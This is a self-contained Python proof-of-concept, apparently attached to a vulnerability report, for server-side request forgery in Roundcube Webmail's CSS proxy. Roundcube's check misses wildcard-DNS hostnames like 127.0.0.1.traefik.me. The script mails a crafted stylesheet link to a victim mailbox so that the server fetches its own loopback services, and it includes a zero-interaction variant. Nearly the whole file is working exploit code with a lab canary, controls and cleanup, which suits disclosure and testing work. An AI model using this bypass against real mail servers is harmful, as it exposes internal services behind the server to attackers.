#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# Requirements: python3 (3.8+).  Third-party: requests  [pip install requests].  Everything else is stdlib.
"""
Roundcube Webmail -- SSRF in the CSS proxy (`modcss`) via the incomplete
`rcube_utils::is_local_url()` guard, which tests the HOSTNAME STRING and never
resolves it.

    CWE-918 (SSRF) / CWE-350 (reliance on reverse DNS name)

Self-contained PoC -- no imports from any other file, and it starts and stops the
internal canary service itself.  Reproduces, end to end:

  [main]     <link href="http://127.0.0.1.traefik.me:19999/canary.css">
             -> guard passes -> Roundcube rewrites the link to modcss ->
                the SERVER fetches its own loopback -> canary returned.
  [control]  the SAME destination spelled as a literal IP,
             <link href="http://127.0.0.1:19999/canary.css">
             -> guard blocks -> modcss 403 -> zero fetches.
  [variant]  lvh.me and localtest.me (other wildcard-DNS services the guard misses).
  [always]   a deployment with $config['show_images'] = 2 ("Always allow"):
             the victim only has to OPEN the message.

  The destination is bound to 127.0.0.1 INSIDE the Roundcube container, so it is
  unreachable from the attacker's machine -- reaching it proves the request was
  issued by the Roundcube server.

Verification status
  This file is the standalone form of the PoC that produced the recorded run
  quoted in REPORT.md section 10 (official Roundcube 1.7.4 release, real
  nginx/php-fpm/dovecot/postfix/MariaDB stack).  The URLs, the oracles and every
  assertion are unchanged.  Two things were made self-contained for manual
  reproduction: the internal canary listener is started/stopped by this script,
  and the victim login defaults to form login (the recorded run used the lab's
  OIDC provider -- available here via `--oidc`).

Preconditions to reproduce
  1. Roundcube with the CSS proxy reachable; an account you can log into
     (--victim / --password), or `--oidc` + `--idp`.
  2. Shell access to the Roundcube container (--container) so the canary service
     can be bound to its loopback.  `php` must exist in that container
     (it does in the official image).
  3. Outbound DNS from the container must resolve *.traefik.me / lvh.me /
     localtest.me -- they are public wildcard-DNS services.
  4. For the `always` leg: --rc-config pointing at the container's config.inc.php.

Footprint: creates /tmp/ssrf + /tmp/ssrf.log inside the container and removes them
on exit; the `always` leg restores config.inc.php byte-for-byte.

Usage
  python3 poc.py
  python3 poc.py --legs main,control
  python3 poc.py --url http://127.0.0.1:8082 --container rcprod-mail --victim alice@lab.local
  python3 poc.py --oidc --idp http://127.0.0.1:8099
  python3 poc.py --help
"""
import argparse
import hashlib
import imaplib
import re
import subprocess
import sys
import time
from email.message import EmailMessage
from email.utils import formatdate, make_msgid

import requests

try:
    requests.packages.urllib3.disable_warnings()
except Exception:
    pass


# --------------------------------------------------------------------------- #
#  container shell
# --------------------------------------------------------------------------- #
class Shell:
    def __init__(self, container):
        self.container = container

    def run(self, cmd, input_bytes=None):
        p = subprocess.run(["docker", "exec"] + (["-i"] if input_bytes is not None else [])
                           + [self.container, "sh", "-c", cmd],
                           input=input_bytes, capture_output=True)
        return p.stdout.decode("utf-8", "replace")

    def read(self, path):
        return self.run(f"cat {path} 2>/dev/null")

    def write(self, path, text):
        self.run(f"cat > {path}", input_bytes=text.encode())


# --------------------------------------------------------------------------- #
#  login
# --------------------------------------------------------------------------- #
def sess():
    s = requests.Session()
    s.verify = False
    return s


def login_form(base, user, password):
    """Ordinary webmail login. Returns (session, authenticated)."""
    s = sess()
    r = s.get(f"{base}/", timeout=20)
    m = (re.search(r'"request_token":"([^"]+)"', r.text)
         or re.search(r'name="_token"\s+value="([^"]+)"', r.text))
    token = m.group(1) if m else ""
    r = s.post(f"{base}/?_task=login", data={
        "_token": token, "_task": "login", "_action": "login",
        "_timezone": "_default_", "_url": "", "_user": user, "_pass": password,
    }, timeout=30, allow_redirects=True)
    return s, ('"task":"mail"' in r.text)


def login_oidc(base, idp, email):
    """OIDC login through `idp` (the deployment's trusted provider)."""
    v = sess()
    v.get(f"{base}/", timeout=15)
    r = v.get(f"{base}/index.php?_task=login&_action=oauth", timeout=20, allow_redirects=False)
    loc = r.headers.get("Location", "")
    if "/authorize" not in loc:
        raise RuntimeError(f"no IdP redirect ({r.status_code}) {loc!r}")
    state = re.search(r"[?&]state=([^&]+)", loc).group(1)
    r2 = v.get(loc + f"&login_hint={email}", timeout=20, allow_redirects=False)
    m = re.search(r"[?&]code=([^&]+)", r2.headers.get("Location", ""))
    if not m:
        raise RuntimeError(f"no code from IdP: {r2.headers.get('Location')!r}")
    r3 = v.get(f"{base}/index.php/login/oauth?code={m.group(1)}&state={state}",
               timeout=30, allow_redirects=True)
    return v, ('"task":"mail"' in r3.text)


# --------------------------------------------------------------------------- #
#  internal canary service
# --------------------------------------------------------------------------- #
class Canary:
    """php -S bound to 127.0.0.1 INSIDE the Roundcube container."""

    def __init__(self, sh, port, selector):
        self.sh, self.port, self.sel = sh, port, selector

    def start(self):
        self.sh.run(f"pkill -f '[p]hp -S 127.0.0.1:{self.port}' ; "
                    f"rm -rf /tmp/ssrf /tmp/ssrf.log ; mkdir -p /tmp/ssrf")
        self.sh.write("/tmp/ssrf/canary.css", f"#{self.sel} {{ color: red; }}\n")
        subprocess.run(["docker", "exec", "-d", self.sh.container, "sh", "-c",
                        f"php -S 127.0.0.1:{self.port} -t /tmp/ssrf "
                        f">>/tmp/ssrf.log 2>&1"], capture_output=True)
        time.sleep(1.5)
        listening = "LISTEN" in self.sh.run(f"ss -ltn 2>/dev/null | grep ':{self.port}'")
        return listening

    def stop(self):
        self.sh.run(f"pkill -f '[p]hp -S 127.0.0.1:{self.port}' ; "
                    f"rm -rf /tmp/ssrf /tmp/ssrf.log")

    def hits(self):
        log = self.sh.run("cat /tmp/ssrf.log")
        return log.count("[200]: GET /canary.css"), log


# --------------------------------------------------------------------------- #
#  mail
# --------------------------------------------------------------------------- #
def append_mail(host, port, user, password, html, subject):
    msg = EmailMessage()
    msg["From"] = "attacker@evil.example"
    msg["To"] = user
    msg["Subject"] = subject
    msg["Date"] = formatdate(time.time())
    msg["Message-ID"] = make_msgid(domain="evil.example")
    msg.set_content("plain fallback")
    msg.add_alternative(html, subtype="html")
    M = imaplib.IMAP4(host, port)
    M.login(user, password)
    typ, data = M.append("INBOX", "\\Seen",
                         imaplib.Time2Internaldate(time.time()), msg.as_bytes())
    uid = None
    if data and data[0]:
        mm = re.search(rb"APPENDUID \d+ (\d+)", data[0])
        if mm:
            uid = int(mm.group(1))
    if uid is None:
        typ, d = M.select("INBOX")
        uid = int(d[0])
    M.logout()
    return uid


# --------------------------------------------------------------------------- #
#  web plumbing
# --------------------------------------------------------------------------- #
def show(v, base, uid, safe=True):
    q = "&_safe=1" if safe else ""
    return v.get(f"{base}/index.php?_task=mail&_action=show&_mbox=INBOX&_uid={uid}"
                 f"&_framed=1{q}", timeout=30)


def modcss_get(v, base, url):
    key = f"tmp-{hashlib.md5(url.encode()).hexdigest()}.css"
    r = v.get(f"{base}/index.php?_task=utils&_action=modcss&_u={key}", timeout=30)
    return key, r.status_code, r.text


# --------------------------------------------------------------------------- #
def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--url", default="http://127.0.0.1:8082")
    ap.add_argument("--victim", default="alice@lab.local")
    ap.add_argument("--password", default="Alice123!")
    ap.add_argument("--oidc", action="store_true", help="log in via OIDC instead of the form")
    ap.add_argument("--idp", default="http://127.0.0.1:8099")
    ap.add_argument("--container", default="rcprod-mail")
    ap.add_argument("--canary-port", type=int, default=19999)
    ap.add_argument("--canary-selector", default="f31canary")
    ap.add_argument("--imap-host", default="127.0.0.1")
    ap.add_argument("--imap-port", type=int, default=1144)
    ap.add_argument("--rc-config", default="/var/www/html/config/config.inc.php")
    ap.add_argument("--legs", default="main,control,variant,always")
    args = ap.parse_args()

    base = args.url.rstrip("/")
    legs = set(args.legs.split(","))
    sh = Shell(args.container)
    canary = Canary(sh, args.canary_port, args.canary_selector)
    sel = args.canary_selector

    canary_url = f"http://127.0.0.1.traefik.me:{args.canary_port}/canary.css"
    control_url = f"http://127.0.0.1:{args.canary_port}/canary.css"
    variant_urls = [f"http://lvh.me:{args.canary_port}/canary.css",
                    f"http://foo.localtest.me:{args.canary_port}/canary.css"]

    print(f"[*] target   : {base}")
    print(f"[*] victim   : {args.victim}")
    print(f"[*] internal : {canary_url}  (127.0.0.1:{args.canary_port} INSIDE {args.container})")
    print(f"[*] legs     : {sorted(legs)}\n")

    listening = canary.start()
    print(f"[0] canary listener on container loopback : {listening}")
    if not listening:
        print("[!] could not start the canary service (is php present in "
              f"{args.container}?).  Aborting.")
        return 3

    ok = True
    try:
        if args.oidc:
            v, authed = login_oidc(base, args.idp, args.victim)
        else:
            v, authed = login_form(base, args.victim, args.password)
        print(f"[1] victim login ........... authenticated={authed}")
        if not authed:
            print("!! victim login failed -- check --victim/--password/--url (or --oidc)")
            return 1

        base_hits, _ = canary.hits()
        print(f"    internal-service hits before = {base_hits}")

        # ------------------------------------------------------------ main --
        if "main" in legs:
            print(f"\n[2] MAIN: deliver a real HTML mail with <link href=\"{canary_url}\">")
            uid = append_mail(args.imap_host, args.imap_port, args.victim, args.password,
                              f'<html><head><link rel="stylesheet" href="{canary_url}">'
                              f'</head><body>hello</body></html>', "ssrf-main")
            key = f"tmp-{hashlib.md5(canary_url.encode()).hexdigest()}.css"
            _, html_ns = show(v, base, uid, safe=False)
            print(f"    [precondition] remote content BLOCKED -> "
                  f"link present={canary_url in html_ns}  rewritten={key in html_ns}")
            st, html = show(v, base, uid, safe=True)
            got = key in html
            print(f"    mail uid={uid}  show HTTP {st}")
            print(f"    Roundcube REWROTE the <link> to modcss  = {got}")
            print(f"      (rewritten key = {key})")
            _, code, body = modcss_get(v, base, canary_url)
            time.sleep(0.5)
            after, _ = canary.hits()
            hit = after > base_hits
            print(f"    GET modcss _u={key} -> HTTP {code}")
            print(f"    internal-service hits after  = {after}   (delta {after - base_hits})")
            print(f"    server-side fetch occurred   = {hit}")
            print(f"    response carried canary      = {sel in body}")
            print(f"    body = {body.strip()[:160]!r}")
            main_ok = got and hit and (sel in body)
            print(f"    --> {'SSRF CONFIRMED' if main_ok else 'NOT reproduced'}")
            ok = ok and main_ok

        # --------------------------------------------------------- control --
        if "control" in legs:
            print(f"\n[3] CONTROL: same message but href=\"{control_url}\" (a literal local IP)")
            b0, _ = canary.hits()
            uid = append_mail(args.imap_host, args.imap_port, args.victim, args.password,
                              f'<html><head><link rel="stylesheet" href="{control_url}">'
                              f'</head><body>hello</body></html>', "ssrf-control")
            st, html = show(v, base, uid, safe=True)
            key = f"tmp-{hashlib.md5(control_url.encode()).hexdigest()}.css"
            got = key in html
            print(f"    mail uid={uid}  show HTTP {st}")
            print(f"    Roundcube REWROTE the <link> to modcss  = {got}   (expected False)")
            _, code, _ = modcss_get(v, base, control_url)
            time.sleep(0.5)
            b1, _ = canary.hits()
            print(f"    GET modcss -> HTTP {code}   (expected 403)")
            print(f"    internal-service hits delta  = {b1 - b0}   (expected 0)")
            ctl_ok = (not got) and code == 403 and (b1 == b0)
            print(f"    --> guard held for the literal IP: {ctl_ok}")
            ok = ok and ctl_ok

        # --------------------------------------------------------- variant --
        if "variant" in legs:
            print("\n[4] VARIANT: other wildcard-DNS services the guard also misses")
            for u in variant_urls:
                b0, _ = canary.hits()
                uid = append_mail(args.imap_host, args.imap_port, args.victim, args.password,
                                  f'<html><head><link rel="stylesheet" href="{u}">'
                                  f'</head><body>x</body></html>', "ssrf-variant")
                _, html = show(v, base, uid, safe=True)
                key = f"tmp-{hashlib.md5(u.encode()).hexdigest()}.css"
                got = key in html
                _, code, _ = modcss_get(v, base, u)
                time.sleep(0.4)
                b1, _ = canary.hits()
                print(f"    {u:48s} rewritten={got}  modcss={code}  fetch_delta={b1 - b0}")
                ok = ok and got and code == 200 and (b1 > b0)

        # ---------------------------------------------------------- always --
        if "always" in legs:
            print("\n[5] ZERO-INTERACTION: deployment with $config['show_images'] = 2 "
                  "('Always allow')")
            raw = sh.read(args.rc_config)
            if not raw:
                print(f"    !! cannot read {args.rc_config} in the container; skipping")
            else:
                b0, _ = canary.hits()
                try:
                    sh.write(args.rc_config, raw + "\n$config['show_images'] = 2;\n")
                    time.sleep(3.5)          # opcache.revalidate_freq
                    always_url = canary_url + "?always=1"
                    uid = append_mail(args.imap_host, args.imap_port, args.victim,
                                      args.password,
                                      f'<html><head><link rel="stylesheet" href="{always_url}">'
                                      f'</head><body>x</body></html>', "ssrf-always")
                    # NOTE: no _safe=1 -- the victim merely opens the message
                    _, html = show(v, base, uid, safe=False)
                    key = f"tmp-{hashlib.md5(always_url.encode()).hexdigest()}.css"
                    got = key in html
                    _, code, body = modcss_get(v, base, always_url)
                    time.sleep(0.5)
                    b1, _ = canary.hits()
                    print(f"    url = {always_url}")
                    print(f"    show WITHOUT _safe=1 -> link rewritten = {got}")
                    print(f"    modcss HTTP {code}   canary={sel in body}   fetch_delta={b1 - b0}")
                    always_ok = got and code == 200 and (b1 > b0)
                    print(f"    --> no user interaction required: {always_ok}")
                    ok = ok and always_ok
                finally:
                    sh.write(args.rc_config, raw)
                    time.sleep(3.0)

    finally:
        canary.stop()

    print("\n" + "=" * 74)
    print(f"RESULT: {'VULNERABLE' if ok else 'NOT REPRODUCED'} "
          "[SSRF via incomplete is_local_url() in the modcss CSS proxy]")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
